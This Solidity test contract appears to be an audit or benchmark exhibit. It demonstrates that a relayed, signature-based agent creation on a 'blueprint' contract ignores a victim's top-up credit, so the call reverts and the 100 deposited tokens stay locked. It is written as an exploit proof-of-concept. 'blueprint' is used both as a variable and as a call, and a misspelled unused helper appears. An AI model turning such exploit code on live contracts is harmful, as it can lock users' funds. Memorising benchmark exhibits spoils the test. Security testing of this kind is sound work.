// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_212_L03_r1 is ExhibitHarness {
    uint256 constant SIGNER_PK = 0xA11CE;
    uint256 constant RELAYER_PK = 0xB0B;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _topUpAll(address signer) private {
        mockToken.mint(signer, 100e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 100e18);
        vm.prank(signer);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_mistake", 1);

        address signer = vm.addr(SIGNER_PK);
        address relayer = vm.addr(RELAYER_PK);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint()));

        _setupPayment();
        _topUpAll(signer);

        assertEq(mockToken.balanceOf(signer), 0, "signer spent all tokens on topup");
        assertEq(blueprint.userTopUpMp(signer, address(mockToken)), 100e18, "credit recorded");

        bytes32 pid = keccak256("project-l03");
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits; contract pulls fresh ERC20 from signer, ignoring topup credit -> revert
        vm.prank(relayer);
        vm.expectRevert();
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        // Topup credit remains untouched and unusable
        assertEq(blueprint.userTopUpMp(signer, address(mockToken)), 100e18, "topup credit never consumed");
    }

    function bluepint() private view returns (address) {
        return address(blueprint);
    }
}
